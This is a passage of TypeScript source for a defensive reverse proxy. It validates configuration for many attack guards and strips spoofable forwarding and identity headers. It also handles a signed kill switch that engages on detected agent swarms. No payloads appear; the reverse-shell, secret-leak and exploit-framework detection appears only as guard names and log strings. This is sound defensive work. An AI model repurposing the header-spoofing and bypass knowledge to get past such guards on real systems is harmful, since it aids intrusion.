  for (const peer of config?.vpn?.peers ?? []) {
    if (peer?.name && peerNames.has(String(peer.name))) {
      errors.push("duplicate vpn peer name: " + peer.name);
    }
    peerNames.add(String(peer?.name));
    if (peer?.notBefore && Number.isNaN(Date.parse(peer.notBefore))) {
      errors.push("vpn peer " + peer.name + " notBefore is not a valid date");
    }
    if (peer?.expiresAt && Date.parse(peer.expiresAt) <= Date.now()) {
      warnings.push("vpn peer " + peer.name + " has already expired");
    }
    if (peer?.ip && config?.vpn?.networks?.length &&
        !config.vpn.networks.some((cidr: string) =>
          ipInCidr(String(peer.ip).split("/")[0], cidr))) {
      warnings.push("vpn peer " + peer.name + " ip " + peer.ip +
        " is outside vpn.networks — it can never connect");
    }
  }
  if (config?.dropbox?.mode === "off") {
    errors.push("dropbox guard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.dropbox?.mode === "monitor") {
    warnings.push("dropbox guard is in monitor mode — forged webhooks/links are logged, not blocked");
  }
  for (const path of config?.dropbox?.webhookPaths ?? []) {
    if (!String(path).startsWith("/")) {
      errors.push("dropbox.webhookPaths entries must start with /: " + path);
    }
  }
  if (config?.dropbox?.webhookPaths?.length &&
      !process.env[config.dropbox.appSecretEnv ?? "DROPBOX_APP_SECRET"]) {
    warnings.push("dropbox webhook paths set but DROPBOX_APP_SECRET is not set — webhooks will fail closed");
  }
  if (config?.killSwitch && !process.env[config.killSwitch.ownerKeyEnv ?? "KILL_SWITCH_KEY"]) {
    warnings.push("killSwitch configured but KILL_SWITCH_KEY is not set — owner commands will be refused");
  }
  if (config?.legacyGuard?.mode === "monitor") warnings.push("legacyGuard is in monitor mode — legacy paths are logged, not blocked");
  if (config?.ddosGuard?.mode === "monitor") warnings.push("ddosGuard is in monitor mode — floods are logged, not shed");
  if (config?.sentinel?.mode === "off") {
    errors.push("sentinel cannot be switched off — use monitor mode to watch first");
  }
  if (config?.sentinel?.mode === "monitor") {
    warnings.push("sentinel is in monitor mode — encoded-body/canonicalisation/DLP hits are logged, not blocked");
  }
  if (config?.cloneGuard?.mode === "monitor") {
    warnings.push("cloneGuard is in monitor mode — rebuild/clone attempts are logged, not blocked");
  }
  if (config?.secretShellGuard?.mode === "off") {
    errors.push("secretShellGuard cannot be switched off — use monitor mode to watch first");
  }
  for (const pattern of config?.secretShellGuard?.allowlistRegexes ?? []) {
    if (/^\.\*\$?$|^\.\+\$?$/.test(String(pattern))) {
      errors.push("secretShellGuard.allowlistRegexes must be narrow — a match-all allowlist hides every secret");
    }
    try { new RegExp(String(pattern)); }
    catch { errors.push("secretShellGuard.allowlistRegexes has an invalid regex: " + pattern); }
  }
  if (config?.secretShellGuard?.mode === "monitor") {
    warnings.push("secretShellGuard is in monitor mode — secret/reverse-shell hits are logged, not blocked");
  }
  if (config?.adPathGuard?.mode === "off") {
    errors.push("adPathGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.adPathGuard?.mode === "monitor") {
    warnings.push("adPathGuard is in monitor mode — AD collector/attack hits are logged, not blocked");
  }
  if (config?.adPathGuard?.blockScore !== undefined &&
      !(config.adPathGuard.blockScore >= 10 && config.adPathGuard.blockScore <= 100)) {
    errors.push("adPathGuard.blockScore must be between 10 and 100");
  }
  if (config?.exploitGuard?.mode === "off") {
    errors.push("exploitGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.exploitGuard?.mode === "monitor") {
    warnings.push("exploitGuard is in monitor mode — exploit-framework hits are logged, not blocked");
  }
  if (config?.exploitGuard?.blockScore !== undefined &&
      !(config.exploitGuard.blockScore >= 10 && config.exploitGuard.blockScore <= 100)) {
    errors.push("exploitGuard.blockScore must be between 10 and 100");
  }
  if (config?.twoFactor?.mode === "off") {
    errors.push("twoFactor cannot be switched off — use monitor mode to watch first");
  }
  if (config?.twoFactor?.mode === "monitor") {
    warnings.push("twoFactor is in monitor mode — user areas are NOT 2FA-gated yet");
  }
  if ((config?.twoFactor?.userPaths?.length ?? 0) > 0 &&
      !process.env[config.twoFactor.assertionKeyEnv ?? "TWO_FACTOR_KEY"]) {
    errors.push("twoFactor.userPaths configured but " +
      (config.twoFactor.assertionKeyEnv ?? "TWO_FACTOR_KEY") + " is not set");
  }
  const emailCodes = config?.twoFactor?.emailCodes;
  if (emailCodes?.enabled === true) {
    const webhookEnv = emailCodes.webhookUrlEnv ?? "EMAIL_2FA_WEBHOOK_URL";
    const ownerEnv = emailCodes.ownerEmailEnv ?? "EMAIL_2FA_TO";
    if (!process.env[webhookEnv]) {
      errors.push("twoFactor.emailCodes.enabled but " + webhookEnv + " is not set");
    } else {
      try {
        const u = new URL(process.env[webhookEnv]!);
        const local = ["localhost", "127.0.0.1", "::1"].includes(u.hostname);
        if (u.protocol !== "https:" && !(local && u.protocol === "http:")) {
          errors.push(webhookEnv + " must be https (http only for localhost testing)");
        }
        if (u.username || u.password) errors.push(webhookEnv + " must not embed credentials");
      } catch { errors.push(webhookEnv + " is not a valid URL"); }
    }
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(process.env[ownerEnv] ?? "")) {
      errors.push("twoFactor.emailCodes.enabled but " + ownerEnv +
        " is not set to the owner's email address");
    }
    if (!process.env[emailCodes.webhookKeyEnv ?? "EMAIL_2FA_WEBHOOK_KEY"]) {
      warnings.push("email code webhook has no HMAC key set — set " +
        (emailCodes.webhookKeyEnv ?? "EMAIL_2FA_WEBHOOK_KEY") + " so your mailer can verify requests");
    }
  }
  for (const [field, min, max] of [["expiryMinutes", 1, 30], ["maxAttempts", 1, 10],
      ["resendCooldownSeconds", 0, 600], ["maxSendsPerHour", 1, 20]] as const) {
    const value = emailCodes?.[field];
    if (value !== undefined && !(value >= min && value <= max)) {
      errors.push(`twoFactor.emailCodes.${field} must be between ${min} and ${max}`);
    }
  }
  if (emailCodes?.allowUserMethod === true) {
    warnings.push("email accepted as a user 2FA method — weaker than authenticator/passkey; keep stronger methods available");
  }
  for (const [field, max] of [["freshMinutes", 120], ["sessionMinutes", 1440]] as const) {
    const value = config?.twoFactor?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`twoFactor.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.sqlGuard?.mode === "off") {
    errors.push("sqlGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.sqlGuard?.mode === "monitor") {
    warnings.push("sqlGuard is in monitor mode — SQL injection hits are logged, not blocked");
  }
  if (config?.sqlGuard?.blockScore !== undefined &&
      !(config.sqlGuard.blockScore >= 10 && config.sqlGuard.blockScore <= 100)) {
    errors.push("sqlGuard.blockScore must be between 10 and 100");
  }
  if (config?.osintPrivacyGuard?.mode === "off") {
    errors.push("osintPrivacyGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.osintPrivacyGuard?.mode === "monitor") {
    warnings.push("osintPrivacyGuard is in monitor mode — OSINT/phone-tracking hits are logged, not blocked");
  }
  if (config?.osintPrivacyGuard?.blockScore !== undefined &&
      !(config.osintPrivacyGuard.blockScore >= 10 && config.osintPrivacyGuard.blockScore <= 100)) {
    errors.push("osintPrivacyGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxDistinctNumbersPerHour", 1000],
      ["maxPhonesPerResponse", 1000]] as const) {
    const value = config?.osintPrivacyGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`osintPrivacyGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.subdomainGuard?.mode === "off") {
    errors.push("subdomainGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.subdomainGuard?.mode === "monitor") {
    warnings.push("subdomainGuard is in monitor mode — subdomain-discovery hits are logged, not blocked");
  }
  if (config?.subdomainGuard?.blockScore !== undefined &&
      !(config.subdomainGuard.blockScore >= 10 && config.subdomainGuard.blockScore <= 100)) {
    errors.push("subdomainGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxDistinctHostsPerHour", 1000],
      ["maxSubdomainsPerResponse", 1000]] as const) {
    const value = config?.subdomainGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`subdomainGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.censysGuard?.mode === "off") {
    errors.push("censysGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.censysGuard?.mode === "monitor") {
    warnings.push("censysGuard is in monitor mode — attack-surface hits are logged, not blocked");
  }
  if (config?.censysGuard?.blockScore !== undefined &&
      !(config.censysGuard.blockScore >= 10 && config.censysGuard.blockScore <= 100)) {
    errors.push("censysGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxDistinctTargetsPerHour", 1000],
      ["maxServicesPerResponse", 1000]] as const) {
    const value = config?.censysGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`censysGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.malwareGuard?.mode === "off") {
    errors.push("malwareGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.malwareGuard?.mode === "monitor") {
    warnings.push("malwareGuard is in monitor mode — malware hits are logged, not blocked");
  }
  if (config?.malwareGuard?.blockScore !== undefined &&
      !(config.malwareGuard.blockScore >= 10 && config.malwareGuard.blockScore <= 100)) {
    errors.push("malwareGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxSamplesPerResponse", 1000]] as const) {
    const value = config?.malwareGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`malwareGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.staticGuard?.mode === "off") {
    errors.push("staticGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.staticGuard?.mode === "monitor") {
    warnings.push("staticGuard is in monitor mode — static malware-pattern hits are logged, not blocked");
  }
  if (config?.staticGuard?.blockScore !== undefined &&
      !(config.staticGuard.blockScore >= 10 && config.staticGuard.blockScore <= 100)) {
    errors.push("staticGuard.blockScore must be between 10 and 100");
  }
  if (config?.staticGuard?.maxSamplesPerResponse !== undefined &&
      !(config.staticGuard.maxSamplesPerResponse >= 1 &&
        config.staticGuard.maxSamplesPerResponse <= 1000)) {
    errors.push("staticGuard.maxSamplesPerResponse must be between 1 and 1000");
  }
  if (config?.scamGuard?.mode === "off") {
    errors.push("scamGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.scamGuard?.mode === "monitor") {
    warnings.push("scamGuard is in monitor mode — scam-lure hits are logged, not blocked");
  }
  if (config?.scamGuard?.blockScore !== undefined &&
      !(config.scamGuard.blockScore >= 10 && config.scamGuard.blockScore <= 100)) {
    errors.push("scamGuard.blockScore must be between 10 and 100");
  }
  if (config?.videoToolsGuard?.mode === "off") {
    errors.push("videoToolsGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.videoToolsGuard?.mode === "monitor") {
    warnings.push("videoToolsGuard is in monitor mode — video-tool hits are logged, not blocked");
  }
  if (config?.videoToolsGuard?.blockScore !== undefined &&
      !(config.videoToolsGuard.blockScore >= 10 && config.videoToolsGuard.blockScore <= 100)) {
    errors.push("videoToolsGuard.blockScore must be between 10 and 100");
  }
  if (config?.videoToolsGuard?.maxCapturesPerResponse !== undefined &&
      !(config.videoToolsGuard.maxCapturesPerResponse >= 1 &&
        config.videoToolsGuard.maxCapturesPerResponse <= 1000)) {
    errors.push("videoToolsGuard.maxCapturesPerResponse must be between 1 and 1000");
  }
  if (config?.whatsappGuard?.mode === "off") {
    errors.push("whatsappGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.whatsappGuard?.mode === "monitor") {
    warnings.push("whatsappGuard is in monitor mode — WhatsApp takeover hits are logged, not blocked");
  }
  if (config?.whatsappGuard?.blockScore !== undefined &&
      !(config.whatsappGuard.blockScore >= 10 && config.whatsappGuard.blockScore <= 100)) {
    errors.push("whatsappGuard.blockScore must be between 10 and 100");
  }
  if (config?.defenceToolsGuard?.mode === "off") {
    errors.push("defenceToolsGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.defenceToolsGuard?.mode === "monitor") {
    warnings.push("defenceToolsGuard is in monitor mode — defence-tool abuse hits are logged, not blocked");
  }
  if (config?.defenceToolsGuard?.blockScore !== undefined &&
      !(config.defenceToolsGuard.blockScore >= 10 && config.defenceToolsGuard.blockScore <= 100)) {
    errors.push("defenceToolsGuard.blockScore must be between 10 and 100");
  }
  if (config?.defenceToolsGuard?.maxFindingsPerResponse !== undefined &&
      !(config.defenceToolsGuard.maxFindingsPerResponse >= 1 &&
        config.defenceToolsGuard.maxFindingsPerResponse <= 1000)) {
    errors.push("defenceToolsGuard.maxFindingsPerResponse must be between 1 and 1000");
  }
  if (config?.blackTraceGuard?.mode === "off") {
    errors.push("blackTraceGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.blackTraceGuard?.mode === "monitor") {
    warnings.push("blackTraceGuard is in monitor mode — OSINT tracing hits are logged, not blocked");
  }
  if (config?.blackTraceGuard?.blockScore !== undefined &&
      !(config.blackTraceGuard.blockScore >= 10 && config.blackTraceGuard.blockScore <= 100)) {
    errors.push("blackTraceGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxDistinctIdentitiesPerHour", 10000],
      ["maxIdentitiesPerResponse", 1000]] as const) {
    const value = config?.blackTraceGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`blackTraceGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.agentSwarmGuard?.mode === "off") {
    errors.push("agentSwarmGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.agentSwarmGuard?.mode === "monitor") {
    warnings.push("agentSwarmGuard is in monitor mode — agent swarm hits are logged, not blocked");
  }
  if (config?.agentSwarmGuard?.blockScore !== undefined &&
      !(config.agentSwarmGuard.blockScore >= 10 && config.agentSwarmGuard.blockScore <= 100)) {
    errors.push("agentSwarmGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["windowMinutes", 60], ["maxSourcesPerPayload", 1000],
      ["maxIpsPerFingerprint", 1000], ["maxSourcesPerPathPerMinute", 10000],
      ["maxEndpointsPerSwarm", 1000], ["maxBurstPerMinute", 100000],
      ["maxSourcesPerCategory", 1000]] as const) {
    const value = config?.agentSwarmGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`agentSwarmGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.userAccessGuard?.mode === "off") {
    errors.push("userAccessGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.userAccessGuard?.mode === "monitor") {
    warnings.push("userAccessGuard is in monitor mode — agent user-access is logged, not blocked");
  }
  if (config?.userAccessGuard?.freshMinutes !== undefined &&
      !(config.userAccessGuard.freshMinutes >= 1 && config.userAccessGuard.freshMinutes <= 120)) {
    errors.push("userAccessGuard.freshMinutes must be between 1 and 120");
  }
  if (config?.userAccessGuard?.allowEmailMethod === true) {
    warnings.push("email accepted for agent user-access 2FA — weaker than authenticator/passkey");
  }
  if (config?.mobileCompromiseGuard?.mode === "off") {
    errors.push("mobileCompromiseGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.mobileCompromiseGuard?.mode === "monitor") {
    warnings.push("mobileCompromiseGuard is in monitor mode — mobile compromise hits are logged, not blocked");
  }
  if (config?.mobileCompromiseGuard?.blockScore !== undefined &&
      !(config.mobileCompromiseGuard.blockScore >= 10 && config.mobileCompromiseGuard.blockScore <= 100)) {
    errors.push("mobileCompromiseGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxDistinctDevicesPerHour", 10000],
      ["maxIndicatorsPerResponse", 1000], ["freshMinutes", 120]] as const) {
    const value = config?.mobileCompromiseGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`mobileCompromiseGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.deepHlrGuard?.mode === "off") {
    errors.push("deepHlrGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.deepHlrGuard?.mode === "monitor") {
    warnings.push("deepHlrGuard is in monitor mode — Deep-HLR hits are logged, not blocked");
  }
  if (config?.deepHlrGuard?.blockScore !== undefined &&
      !(config.deepHlrGuard.blockScore >= 10 && config.deepHlrGuard.blockScore <= 100)) {
    errors.push("deepHlrGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxDistinctNumbersPerHour", 10000],
      ["maxNumbersPerResponse", 1000]] as const) {
    const value = config?.deepHlrGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`deepHlrGuard.${field} must be between 1 and ${max}`);
    }
  }
  if (config?.anonEyeGuard?.mode === "off") {
    errors.push("anonEyeGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.anonEyeGuard?.mode === "monitor") {
    warnings.push("anonEyeGuard is in monitor mode — Anon Eye hits are logged, not blocked");
  }
  if (config?.anonEyeGuard?.blockScore !== undefined &&
      !(config.anonEyeGuard.blockScore >= 10 && config.anonEyeGuard.blockScore <= 100)) {
    errors.push("anonEyeGuard.blockScore must be between 10 and 100");
  }
  for (const [field, max] of [["maxDistinctIpsPerHour", 10000],
      ["maxIpsPerResponse", 1000]] as const) {
    const value = config?.anonEyeGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`anonEyeGuard.${field} must be between 1 and ${max}`);
    }
  }
  for (const guardName of ["flipperGuard", "firewallSettingsGuard", "artexGuard", "militaryGuard", "eagleOsintGuard", "antiMalwareGuard"] as const) {
    if (config?.[guardName]?.mode === "off") {
      errors.push(`${guardName} cannot be switched off — use monitor mode to watch first`);
    }
    if (config?.[guardName]?.mode === "monitor") {
      warnings.push(`${guardName} is in monitor mode — hits are logged, not blocked`);
    }
    if (config?.[guardName]?.blockScore !== undefined &&
        !(config[guardName].blockScore >= 10 && config[guardName].blockScore <= 100)) {
      errors.push(`${guardName}.blockScore must be between 10 and 100`);
    }
  }
  for (const [field, max] of [["maxDistinctBssidsPerHour", 10000],
      ["maxNetworksPerResponse", 1000]] as const) {
    const value = config?.flipperGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`flipperGuard.${field} must be between 1 and ${max}`);
    }
  }
  for (const [field, max] of [["maxDistinctTargetsPerHour", 10000],
      ["maxFindingsPerResponse", 1000]] as const) {
    const value = config?.artexGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`artexGuard.${field} must be between 1 and ${max}`);
    }
  }
  for (const [field, max] of [["maxDistinctSeedsPerHour", 10000],
      ["maxIdentitiesPerResponse", 1000]] as const) {
    const value = config?.eagleOsintGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`eagleOsintGuard.${field} must be between 1 and ${max}`);
    }
  }
  for (const [field, max] of [["maxDistinctExecutablesPerHour", 10000],
      ["maxPayloadsPerResponse", 1000]] as const) {
    const value = config?.antiMalwareGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`antiMalwareGuard.${field} must be between 1 and ${max}`);
    }
  }
  for (const [field, max] of [["freshMinutes", 60], ["breakGlassMinutes", 60],
      ["maxClassifiedPerResponse", 1000]] as const) {
    const value = config?.militaryGuard?.[field];
    if (value !== undefined && !(value >= 1 && value <= max)) {
      errors.push(`militaryGuard.${field} must be between 1 and ${max}`);
    }
  }
  for (const compartment of config?.militaryGuard?.compartments ?? []) {
    if (!String(compartment?.pathPrefix ?? "").startsWith("/") || !compartment?.clearance) {
      errors.push("militaryGuard.compartments entries need pathPrefix (starting /) and clearance");
    }
  }
  if ((config?.militaryGuard?.criticalPaths?.length ||
       config?.militaryGuard?.compartments?.length) &&
      !process.env[config.militaryGuard.keyEnv ?? "MILITARY_COMMAND_KEY"]) {
    warnings.push("militaryGuard criticalPaths/compartments set but MILITARY_COMMAND_KEY is not set — those actions will fail closed");
  }
  if (config?.firewallSettingsGuard?.freshMinutes !== undefined &&
      !(config.firewallSettingsGuard.freshMinutes >= 1 &&
        config.firewallSettingsGuard.freshMinutes <= 60)) {
    errors.push("firewallSettingsGuard.freshMinutes must be between 1 and 60");
  }
  for (const token of config?.honeytokens ?? []) {
    if (String(token).length < 12) errors.push("honeytokens must be at least 12 characters");
  }
  return { errors, warnings };
}

// ===== the bot: a protective proxy in front of your website =====
// Run: node --experimental-strip-types defence-bot.ts   (settings in config.json)
export function startBot(config: any) {
  const validation = validateConfig(config);
  if (validation.errors.length) {
    throw new Error("Invalid defence config: " + validation.errors.join("; "));
  }
  const d = startDefence({ ...config, gps: config.gpsDevice ? createReadStream(config.gpsDevice).on("error", (e) => console.warn("GPS unavailable:", e.message)) : undefined });
  const saveBlocks = keepBlocks(d.cmd.shield, config.blockFile ?? "blocks.json");
  const target = new URL(config.target); // your website, e.g. http://127.0.0.1:3000
  if (!["http:", "https:"].includes(target.protocol) || target.username || target.password) {
    throw new Error("config.target must be an http(s) URL without embedded credentials");
  }
  const mfaPaths = config.mfaPaths ?? ["/admin", "/api/admin"];
  const persistenceMfa = config.persistenceMfa !== false;
  const gate = mfaGate(mfaPaths, Boolean(config.cert), d.cmd.shield, persistenceMfa,
    config.bindMfaToIp === true, config.twoFactor ?? {});
  const allowedHosts = new Set((config.allowedHosts ?? []).map((h: string) => String(h).toLowerCase()));
  const hopByHop = new Set(["connection", "keep-alive", "proxy-connection",
    "proxy-authenticate", "proxy-authorization", "te", "trailer",
    "transfer-encoding", "upgrade"]);
  const stripHeaders = new Set([
    ...hopByHop,
    "x-forwarded-for", "x-forwarded-host", "x-forwarded-proto", "x-forwarded-port",
    "x-real-ip", "forwarded", "x-original-url", "x-rewrite-url",
    "x-http-method-override", "x-method-override", "via",
    "x-xgo-vpn-peer", "x-xgo-vpn-ts", "x-xgo-vpn-nonce", "x-xgo-vpn-sig",
    "x-xgo-kill-action", "x-xgo-kill-ts", "x-xgo-kill-nonce", "x-xgo-kill-sig",
    "x-xgo-role", "x-xgo-role-ts", "x-xgo-role-sig",
    "x-xgo-commander", "x-xgo-approver", "x-xgo-clearance", "x-xgo-command-ts",
    "x-xgo-command-nonce", "x-xgo-command-sig", "x-xgo-break-glass",
    "x-xgo-2fa-user", "x-xgo-2fa-method", "x-xgo-2fa-ts", "x-xgo-2fa-sig",
    "x-xgo-agent-id", "x-xgo-agent-ts", "x-xgo-agent-sig", "x-agent-id", "x-agent-name", "x-mcp-client", "x-tool-call",
    "dropbox-api-select-user", "dropbox-api-select-admin", "dropbox-api-path-root",
    // Cache-poisoning + spoofable identity/host override headers: the app
    // must only ever see the real client IP/host this proxy verified.
    "x-host", "x-original-host", "x-http-host-override", "x-forwarded-server",
    "x-forwarded-scheme", "x-forwarded-ssl", "x-url", "x-rewrite",
    "cf-connecting-ip", "true-client-ip", "x-client-ip", "x-cluster-client-ip",
    "fastly-client-ip", "x-azure-clientip", "x-azure-socketip",
  ]);
  for (const warning of validation.warnings) d.cmd.record("CONFIG WARNING: " + warning, Date.now(), false);
  // Double-layer firewall: L1 edge/protocol runs first, L2 app/WAF on bodies.
  const firewall = new DoubleFirewall({
    allowedHosts: config.allowedHosts, allowedMethods: config.allowedMethods,
    blockedNetworks: config.blockedNetworks, trustedNetworks: config.trustedNetworks,
    honeytokens: config.honeytokens, ...(config.firewall ?? {}),
    imageGuard: config.imageGuard,
  }, (m) => d.cmd.record(m));
  const aaaGuard = new AaaGuard(config.aaa ?? {}, (m) => d.cmd.record(m));
  const legacyAdminNetwork = config.adminNetwork
    ? (String(config.adminNetwork).includes("/") ? String(config.adminNetwork)
      : String(config.adminNetwork).endsWith(".")
        ? String(config.adminNetwork) + "0/24" : String(config.adminNetwork) + "/32")
    : "";
  const vpnGuard = new VpnGuard({ ...(config.vpn ?? {}),
    networks: [...(config.vpn?.networks ?? []),
      ...(legacyAdminNetwork ? [legacyAdminNetwork] : [])] },
    (m) => d.cmd.record(m));
  const dropboxGuard = new DropboxGuard(config.dropbox ?? {}, (m) => d.cmd.record(m));
  const aiGuard = new AiDefenceGuard(config.aiDefence ?? {}, (m) => d.cmd.record(m));
  const killSwitch = new KillSwitch(config.killSwitch ?? {}, (m) => d.cmd.record(m));
  const legacyGuard = new LegacyGuard(config.legacyGuard ?? {}, (m) => d.cmd.record(m));
  const ddosGuard = new DdosGuard(config.ddosGuard ?? {}, (m) => d.cmd.record(m));
  const sentinelGuard = new SentinelGuard(config.sentinel ?? {}, (m) => d.cmd.record(m));
  const cloneGuard = new CloneGuard(config.cloneGuard ?? {}, (m) => d.cmd.record(m));
  const secretShellGuard = new SecretShellGuard(config.secretShellGuard ?? {}, (m) => d.cmd.record(m));
  const adPathGuard = new AdPathGuard(config.adPathGuard ?? {}, (m) => d.cmd.record(m));
  const exploitGuard = new ExploitGuard(config.exploitGuard ?? {}, (m) => d.cmd.record(m));
  const twoFactorGuard = new TwoFactorGuard(config.twoFactor ?? {}, (m) => d.cmd.record(m));
  const sqlGuard = new SqlGuard(config.sqlGuard ?? {}, (m) => d.cmd.record(m));
  const osintPrivacyGuard = new OsintPrivacyGuard(config.osintPrivacyGuard ?? {}, (m) => d.cmd.record(m));
  const subdomainGuard = new SubdomainGuard(config.subdomainGuard ?? {}, (m) => d.cmd.record(m));
  const censysGuard = new CensysGuard(config.censysGuard ?? {}, (m) => d.cmd.record(m));
  const malwareGuard = new MalwareGuard(config.malwareGuard ?? {}, (m) => d.cmd.record(m));
  const staticGuard = new StaticGuard(config.staticGuard ?? {}, (m) => d.cmd.record(m));
  const scamGuard = new ScamGuard(config.scamGuard ?? {}, (m) => d.cmd.record(m));
  const videoToolsGuard = new VideoToolsGuard(config.videoToolsGuard ?? {}, (m) => d.cmd.record(m));
  const whatsappGuard = new WhatsAppGuard(config.whatsappGuard ?? {}, (m) => d.cmd.record(m));
  const defenceToolsGuard = new DefenceToolsGuard(config.defenceToolsGuard ?? {}, (m) => d.cmd.record(m));
  const blackTraceGuard = new BlackTraceGuard(config.blackTraceGuard ?? {}, (m) => d.cmd.record(m));
  const agentSwarmGuard = new AgentSwarmGuard(config.agentSwarmGuard ?? {}, (m) => d.cmd.record(m));
  const userAccessGuard = new UserAccessAgentGuard(config.userAccessGuard ?? {}, (m) => d.cmd.record(m));
  const mobileCompromiseGuard = new MobileCompromiseGuard(config.mobileCompromiseGuard ?? {}, (m) => d.cmd.record(m));
  const deepHlrGuard = new DeepHlrGuard(config.deepHlrGuard ?? {}, (m) => d.cmd.record(m));
  const anonEyeGuard = new AnonEyeGuard(config.anonEyeGuard ?? {}, (m) => d.cmd.record(m));
  const flipperGuard = new FlipperGuard(config.flipperGuard ?? {}, (m) => d.cmd.record(m));
  const firewallSettingsGuard = new FirewallSettingsGuard(config.firewallSettingsGuard ?? {}, (m) => d.cmd.record(m));
  const artexGuard = new ArtexGuard(config.artexGuard ?? {}, (m) => d.cmd.record(m));
  const militaryGuard = new MilitaryCommandGuard(config.militaryGuard ?? {}, (m) => d.cmd.record(m));
  const eagleOsintGuard = new EagleOsintGuard(config.eagleOsintGuard ?? {}, (m) => d.cmd.record(m));
  const antiMalwareGuard = new AntiMalwareGuard(config.antiMalwareGuard ?? {}, (m) => d.cmd.record(m));
  const handle = (req: any, res: any) => {
    req.ip = String(req.socket.remoteAddress || "unknown").replace(/^::ffff:/, "");
    const l1 = firewall.layer1({ ip: req.ip, method: req.method, url: req.url,
      host: req.headers.host, headers: req.headers, rawHeaders: req.rawHeaders });
    if (!l1.allow) {
      res.statusCode = l1.status ?? 403;
      return res.end("Blocked by firewall layer 1");
    }
    const l3 = firewall.layer3({ ip: req.ip, url: req.url,
      secure: Boolean(config.cert), headers: req.headers });
    if (!l3.allow) {
      res.statusCode = l3.status ?? 403;
      return res.end("Blocked by firewall layer 3");
    }
    const sentinelReq = sentinelGuard.decideRequest({ ip: req.ip, method: req.method,
      url: req.url, headers: req.headers, rawHeaders: req.rawHeaders });
    if (!sentinelReq.allow) {
      d.cmd.shield.agent.addScore(req.ip, 50, sentinelReq.reasons.join("; "));
      res.statusCode = sentinelReq.status ?? 400;
      return res.end("Bad request");
    }
    const earlyPath = normalizePath(String(req.url || "/").split("?")[0]);
    const earlyMethod = String(req.method || "GET").toUpperCase();
    const earlyPersistence = !["GET", "HEAD", "OPTIONS"].includes(earlyMethod) &&
      AGENT_PERSISTENCE.test(earlyPath);
    // Owner kill-switch command channel (signed, replay-proof). If a VPN is
    // configured, the owner must also be on it. Nobody else can use this.
    const killPath = normalizePath(config.killSwitch?.path ?? "/__xgo/kill-switch");
    if (earlyPath === killPath && vpnGuard.configured()) {
      const ownerVpn = vpnGuard.decide({ ip: req.ip, method: req.method,
        path: "/admin", headers: req.headers, protectedPaths: ["/admin"] });
      if (!ownerVpn.allow) {
        res.statusCode = 403; return res.end("Connect to the VPN first");
      }
    }
    const killCommand = killSwitch.command({ method: req.method, path: earlyPath,
      headers: req.headers });
    if (killCommand) {
      res.writeHead(killCommand.status,
        { "content-type": "application/json", "cache-control": "no-store" });
      return res.end(JSON.stringify(killCommand.body));
    }
    if (config.killSwitch?.autoEngageOnSwarm !== false &&
        (d.cmd.shield.agent.isSwarm() || agentSwarmGuard.isSwarm())) {
      killSwitch.engage("autonomous-agent swarm detected", "auto");
    }
    if (dropboxGuard.isWebhookPath(earlyPath) && earlyMethod === "GET") {
      const challenge = dropboxWebhookChallenge(String(req.url || "").split("?")[1] ?? "");
      if (challenge) {
        res.writeHead(200, { "content-type": "text/plain",
          "x-content-type-options": "nosniff", "cache-control": "no-store" });
        return res.end(challenge);
      }
    }
    const secretPath = secretShellGuard.decide({ ip: req.ip, path: earlyPath });
    if (!secretPath.allow) {
      d.cmd.shield.agent.addScore(req.ip, 60, secretPath.reasons.join("; "));
      res.statusCode = secretPath.status ?? 403;
      return res.end("Blocked by secret/shell guard");
    }
